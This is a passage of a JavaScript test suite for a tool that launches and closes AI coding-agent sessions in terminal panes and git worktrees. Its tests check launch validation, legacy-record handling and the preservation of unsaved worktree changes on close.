    ["legacy-wx-self", { repo: dir, path: `${dir}__worktrees/pstack-legacy-wx-self`, branch: "pstack/legacy-wx-self", base: "HEAD", workrex: "pstack-legacy-wx-self" }, /legacy Workrex/],
    ["legacy-git-self", { repo: dir, path: `${dir}__worktrees/pstack-legacy-git-self`, branch: "pstack/legacy-git-self", base: "HEAD", cwd: `${dir}__worktrees/pstack-legacy-git-self` }, /legacy plain-git worktree/],
  ]) {
    rmSync(panesDir(), { recursive: true, force: true });
    mkdirSync(runDir(name), { recursive: true, mode: 0o700 });
    const paneRef = `rex:1:${name}`;
    writeFileSync(join(runDir(name), "state.json"), JSON.stringify({
      name, mux: "rex", harness: "codex", model: "gpt-6.1-sol", effort: "xhigh", access: "write",
      run: runDir(name), cwd: dir, worktree, ids: { pane: paneRef }, startedAt: new Date().toISOString(),
    }));
    const { driver, calls } = makeDriver("rex", {
      alive: (ref) => ref === paneRef,
      isCurrent: (ref) => ref === paneRef,
    });
    const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
    await expect(launch(options({ name: "child", cwd: dir }), deps)).rejects.toThrow(pattern);
    expect(calls.open).toEqual([]);
    expect(calls.split).toEqual([]);
  }
});

test("write launch fails cleanly before creating worktree or pane when .lane.yaml has no <agent> pane or hardcodes another harness", async () => {
  const dir = repo();
  for (const [label, yaml] of [
    ["no-agent", "panes:\n  - command: vim\n  - split: horizontal\n    command: htop\n"],
    ["other-harness", "panes:\n  - command: claude\n"],
  ]) {
    writeFileSync(join(dir, ".lane.yaml"), yaml);
    gitIn(dir, "add", ".lane.yaml");
    gitIn(dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", label);

    const { driver, calls } = makeDriver("rex", { adopt: { [rexSelf]: "rex:1:parent" } });
    const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
    const name = `bad-${label}`;
    await expect(launch(options({ name, harness: "codex", model: "gpt-6.1-sol", access: "write", cwd: dir }), deps))
      .rejects.toThrow(/has no pane that runs the requested agent \(codex\)/);
    expect(calls.open).toEqual([]);
    expect(calls.split).toEqual([]);
    expect(existsSync(`${dir}__worktrees/re-${name}`)).toBe(false);
    expect(branches(dir)).toEqual(["main"]);
    expect(existsSync(runDir(name))).toBe(false);
  }
});

test("closeFinished closes remaining valid finished agents when another finished agent has a legacy record", async () => {
  const dir = repo();
  const parentRef = "rex:1:parent";
  const validRef = "rex:1:valid-fin";
  mkdirSync(runDir("a-legacy-fin"), { recursive: true, mode: 0o700 });
  writeFileSync(join(runDir("a-legacy-fin"), "state.json"), JSON.stringify({
    name: "a-legacy-fin", mux: "rex", harness: "codex", model: "gpt-6.1-sol", effort: "xhigh", access: "write",
    run: runDir("a-legacy-fin"), cwd: dir, delivered: new Date().toISOString(),
    worktree: { repo: dir, path: `${dir}__worktrees/pstack-a-legacy-fin`, branch: "pstack/a-legacy-fin", base: "HEAD", workrex: "pstack-a-legacy-fin" },
    parent: { mux: "rex", pane: parentRef }, ids: { pane: "rex:1:legacy-fin" }, startedAt: new Date().toISOString(),
  }));
  mkdirSync(runDir("b-valid-fin"), { recursive: true, mode: 0o700 });
  writeFileSync(join(runDir("b-valid-fin"), "state.json"), JSON.stringify({
    name: "b-valid-fin", mux: "rex", harness: "codex", model: "gpt-6.1-sol", effort: "xhigh", access: "read",
    run: runDir("b-valid-fin"), cwd: dir, delivered: new Date().toISOString(),
    worktree: null, parent: { mux: "rex", pane: parentRef }, ids: { pane: validRef }, startedAt: new Date().toISOString(),
  }));
  const { driver, calls } = makeDriver("rex", {
    alive: (ref) => ref === parentRef || ref === validRef,
    isCurrent: (ref) => ref === parentRef,
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const res = await closeFinished(deps);
  expect(res.closed.map((c) => c.name)).toEqual(["b-valid-fin"]);
  expect(res.failed).toEqual([
    { name: "a-legacy-fin", error: expect.stringMatching(/legacy Workrex/) },
  ]);
  expect(calls.close.map((c) => c.session)).toEqual([validRef]);
  expect(existsSync(runDir("b-valid-fin"))).toBe(false);
  expect(existsSync(runDir("a-legacy-fin"))).toBe(true);
});

test("ordinary close keeps a dirty worktree after git worktree move and reports the relocated path", async () => {
  const dir = repo();
  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "done\n", "moved-dirty"); return obs("done", { at: 1000 }); },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ name: "moved-dirty", access: "write", cwd: dir }), deps);
  const moved = join(realpathSync(root), "relocated-dirty");
  gitIn(dir, "worktree", "move", out.worktree, moved);
  writeFileSync(join(moved, "a.txt"), "relocated edit\n");

  const closed = await close("moved-dirty", {}, deps);
  expect(closed).toMatchObject({
    closed: true,
    kept: null,
    worktree: { path: moved, removed: false, branch: "pstack/moved-dirty" },
  });
  expect(existsSync(moved)).toBe(true);
  expect(readFileSync(join(moved, "a.txt"), "utf8")).toBe("relocated edit\n");
});

test("ordinary close surfaces pre_remove failure on a relocated clean worktree and CLI exits 1", async () => {
  const dir = repo();
  writeFileSync(join(dir, ".lane.yaml"), 'pre_remove:\n  - "exit 7"\n');
  gitIn(dir, "add", ".lane.yaml");
  gitIn(dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "failing-pre-remove");

  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "done\n", "moved-hook"); return obs("done", { at: 1000 }); },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ name: "moved-hook", access: "write", cwd: dir }), deps);
  const moved = join(realpathSync(root), "relocated-clean");
  gitIn(dir, "worktree", "move", out.worktree, moved);

  const first = await close("moved-hook", {}, deps);
  expect(first).toMatchObject({
    closed: true,
    kept: runDir("moved-hook"),
    worktree: { path: moved, removed: false, branch: "pstack/moved-hook" },
  });
  expect(first.error).toMatch(/pre_remove|exit|7/i);
  expect(existsSync(join(runDir("moved-hook"), "state.json"))).toBe(true);
  expect(existsSync(moved)).toBe(true);

  const printed = [];
  const origLog = console.log;
  console.log = (...args) => printed.push(args.join(" "));
  let exitCode;
  try {
    exitCode = await main(["close", "--name", "moved-hook"], deps);
  } finally {
    console.log = origLog;
  }
  expect(exitCode).toBe(1);
  const parsed = JSON.parse(printed.join("\n"));
  expect(parsed).toMatchObject({
    closed: true,
    kept: runDir("moved-hook"),
    worktree: { path: moved, removed: false, branch: "pstack/moved-hook" },
  });
  expect(parsed.error).toMatch(/pre_remove|exit|7/i);
  expect(existsSync(moved)).toBe(true);
});

test("ordinary close keeps a worktree with an untracked file even when status.showUntrackedFiles=no", async () => {
  const dir = repo();
  gitIn(dir, "config", "status.showUntrackedFiles", "no");
  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "done\n", "untracked-a"); return obs("done", { at: 1000 }); },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ name: "untracked-a", access: "write", cwd: dir }), deps);
  const untrackedFile = join(out.worktree, "notes.txt");
  writeFileSync(untrackedFile, "keep me\n");

  const closed = await close("untracked-a", {}, deps);
  expect(closed).toMatchObject({
    closed: true,
    kept: null,
    worktree: { path: out.worktree, removed: false, branch: "pstack/untracked-a" },
  });
  expect(existsSync(untrackedFile)).toBe(true);
  expect(readFileSync(untrackedFile, "utf8")).toBe("keep me\n");
});

test("mixed .lane.yaml layout targets only the <agent> pane and rejects multiple <agent> panes", async () => {
  const dir = repo();
  writeFileSync(join(dir, ".lane.yaml"), "panes:\n  - command: claude\n  - split: horizontal\n    command: <agent>\n");
  gitIn(dir, "add", ".lane.yaml");
  gitIn(dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "mixed-layout");

  const screens = new Map();
  const { driver, calls } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    open: (_host, opts) => {
      const panes = opts.windows[0].panes;
      const refs = panes.map((pane, idx) => {
        const ref = `rex:ref:pane-${idx}`;
        screens.set(ref, `pane-${idx}: ${pane.run ?? pane.argv?.join(" ") ?? ""}`);
        return { pane, ref };
      });
      const agentEntry = refs.find((entry) => entry.pane.agent) ?? refs[0];
      return agentEntry.ref;
    },
    capture: (ref) => screens.get(ref) ?? "(missing)",
    status: () => { write("result.md", "done\n", "mixed-a"); return obs("done", { at: 1000 }); },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ name: "mixed-a", harness: "codex", model: "gpt-6.1-sol", access: "write", cwd: dir }), deps);
  expect(out.verdict).toBe("done");
  expect(calls.open).toHaveLength(1);
  const openedPanes = calls.open[0].opts.windows[0].panes;
  expect(openedPanes).toHaveLength(2);
  expect(openedPanes[0].agent).toBeUndefined();
  expect(openedPanes[0].run).toContain("claude");
  expect(openedPanes[1].agent).toBe(true);
  expect(openedPanes[1].run).toContain("agent.sh");

  const peeked = await peek("mixed-a", deps);
  expect(peeked.screen).toContain("pane-1:");
  expect(peeked.screen).toContain("agent.sh");
  expect(peeked.screen).not.toContain("pane-0:");
  await close("mixed-a", {}, deps);

  writeFileSync(join(dir, ".lane.yaml"), "panes:\n  - command: <agent>\n  - split: horizontal\n    command: <agent>\n");
  gitIn(dir, "add", ".lane.yaml");
  gitIn(dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "double-agent");
  const second = makeDriver("rex", { adopt: { [rexSelf]: "rex:1:parent" } });
  const deps2 = { driverFor: driverMap({ rex: second.driver }), env: rexEnv(), clock: fakeClock() };
  await expect(launch(options({ name: "double-a", harness: "codex", model: "gpt-6.1-sol", access: "write", cwd: dir }), deps2))
    .rejects.toThrow(/multiple panes running the requested agent \(codex\)/);
  expect(second.calls.open).toEqual([]);
  expect(existsSync(`${dir}__worktrees/re-double-a`)).toBe(false);
  expect(branches(dir)).toEqual(["main"]);
});

test("ordinary close keeps a worktree with an unreachable detached-HEAD commit", async () => {
  const dir = repo();
  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "done\n", "detached-a"); return obs("done", { at: 1000 }); },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ name: "detached-a", access: "write", cwd: dir }), deps);
  const tree = out.worktree;
  gitIn(tree, "switch", "-q", "--detach");
  writeFileSync(join(tree, "detached.txt"), "detached work\n");
  gitIn(tree, "add", "detached.txt");
  gitIn(tree, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "detached commit");
  const detachedSha = gitIn(tree, "rev-parse", "HEAD");

  const closed = await close("detached-a", {}, deps);
  expect(closed).toMatchObject({
    closed: true,
    kept: null,
    worktree: { path: tree, removed: false, branch: "pstack/detached-a" },
  });
  expect(existsSync(tree)).toBe(true);
  expect(gitIn(tree, "rev-parse", "HEAD")).toBe(detachedSha);
});

test("ordinary close preserves pstack/<name> when a pre_remove hook commits to it", async () => {
  const dir = repo();
  writeFileSync(
    join(dir, ".lane.yaml"),
    'pre_remove:\n  - "printf \'checkpoint\\n\' > checkpoint.txt && git add checkpoint.txt && git -c user.name=t -c user.email=t@t commit -q -m \'pre-remove checkpoint\'"\n',
  );
  gitIn(dir, "add", ".lane.yaml");
  gitIn(dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "hook-commit");

  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "done\n", "hook-commit"); return obs("done", { at: 1000 }); },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ name: "hook-commit", access: "write", cwd: dir }), deps);
  const tree = out.worktree;

  const closed = await close("hook-commit", {}, deps);
  expect(closed).toMatchObject({
    closed: true,
    kept: null,
    worktree: { path: tree, removed: true, branch: "pstack/hook-commit" },
  });
  expect(existsSync(tree)).toBe(false);
  expect(branches(dir)).toContain("pstack/hook-commit");
  expect(gitIn(dir, "log", "-1", "--pretty=%s", "pstack/hook-commit")).toBe("pre-remove checkpoint");
});

test("ordinary close does not delete pstack/<name> when it is checked out in another worktree", async () => {
  const dir = repo();
  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "done\n", "checked-out-a"); return obs("done", { at: 1000 }); },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ name: "checked-out-a", access: "write", cwd: dir }), deps);
  const tree = out.worktree;
  gitIn(tree, "switch", "-q", "--detach");
  const other = join(realpathSync(root), "other-wt");
  gitIn(dir, "worktree", "add", "-q", other, "pstack/checked-out-a");
  const otherHead = gitIn(other, "rev-parse", "HEAD");

  const closed = await close("checked-out-a", {}, deps);
  expect(closed).toMatchObject({
    closed: true,
    kept: null,
    worktree: { path: tree, removed: true, branch: "pstack/checked-out-a" },
  });
  expect(existsSync(tree)).toBe(false);
  expect(branches(dir)).toContain("pstack/checked-out-a");
  expect(gitIn(other, "symbolic-ref", "--short", "HEAD")).toBe("pstack/checked-out-a");
  expect(gitIn(other, "rev-parse", "HEAD")).toBe(otherHead);
});

test("close --finished lists pre_remove hook failures under failed and exits 1", async () => {
  const dir = repo();
  writeFileSync(join(dir, ".lane.yaml"), 'pre_remove:\n  - "exit 7"\n');
  gitIn(dir, "add", ".lane.yaml");
  gitIn(dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "fin-hook-fail");

  const parentRef = "rex:1:parent";
  let openCount = 0;
  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: parentRef },
    open: () => `rex:1:fin-open-${++openCount}`,
    split: () => `rex:1:fin-split-${++openCount}`,
    isCurrent: (ref) => ref === parentRef,
    status: (ref) => {
      const name = ref.includes("open") ? "fin-hook-fail" : "fin-ok";
      write("result.md", "done\n", name);
      return obs("done", { at: 1000 });
    },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const hookOut = await launch(options({ name: "fin-hook-fail", access: "write", cwd: dir }), deps);
  await launch(options({ name: "fin-ok", access: "read", cwd: dir }), deps);

  const printed = [];
  const origLog = console.log;
  console.log = (...args) => printed.push(args.join(" "));
  let exitCode;
  try {
    exitCode = await main(["close", "--finished"], deps);
  } finally {
    console.log = origLog;
  }

  expect(exitCode).toBe(1);
  const parsed = JSON.parse(printed.join("\n"));
  expect(parsed.closed.map((c) => c.name)).toEqual(["fin-ok"]);
  expect(parsed.failed).toHaveLength(1);
  expect(parsed.failed[0]).toMatchObject({
    name: "fin-hook-fail",
    closed: true,
    kept: runDir("fin-hook-fail"),
    worktree: { path: hookOut.worktree, removed: false, branch: "pstack/fin-hook-fail" },
  });
  expect(parsed.failed[0].error).toMatch(/pre_remove|exit|7/i);
  expect(existsSync(hookOut.worktree)).toBe(true);
  expect(existsSync(runDir("fin-hook-fail"))).toBe(true);
  expect(existsSync(runDir("fin-ok"))).toBe(false);
});

test("a lane writer inherits the launching worktree map before startup and keeps manual edits on close", async () => {
  const dir = repo();
  const parent = join(root, "re-parent");
  gitIn(dir, "worktree", "add", "-q", "-b", "parent", parent);
  writeFileSync(join(dir, ".lane.yaml"), "files:\n  copy:\n    - .pstack/models.md\n");
  for (const path of [dir, parent]) mkdirSync(join(path, ".pstack"));
  writeFileSync(join(dir, ".pstack/models.md"), "coordinators: opus@medium\n");
  const sheet = join(parent, ".pstack/models.md");
  writeFileSync(sheet, "Private header\nsession hook: off\ncoordinators: gpt-6.3-astra@high\ndefault effort: medium\n");
  const tree = dir + "__worktrees/re-arena-a";
  const file = join(tree, ".pstack/models.md");
  let atStart;
  const { driver } = doneDriver();
  const open = driver.open;
  driver.open = async (...args) => {
    atStart = readFileSync(file, "utf8");
    return open.apply(driver, args);
  };
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options({ access: "write", cwd: parent, session: "codex" }), deps);
  expect(atStart).toContain("coordinators: gpt-6.3-astra@high");
  expect(atStart).toContain("default effort: medium");
  expect(atStart).not.toContain("Private header");
  expect(atStart).not.toContain("session hook");
  expect(gitIn(tree, "status", "--porcelain", "-uall")).toBe("");
  writeFileSync(file, atStart.replace("astra@high", "astra@medium"));
  expect((await close("arena-a", {}, deps)).worktree.removed).toBe(false);
  expect(readFileSync(file, "utf8")).toContain("astra@medium");
});
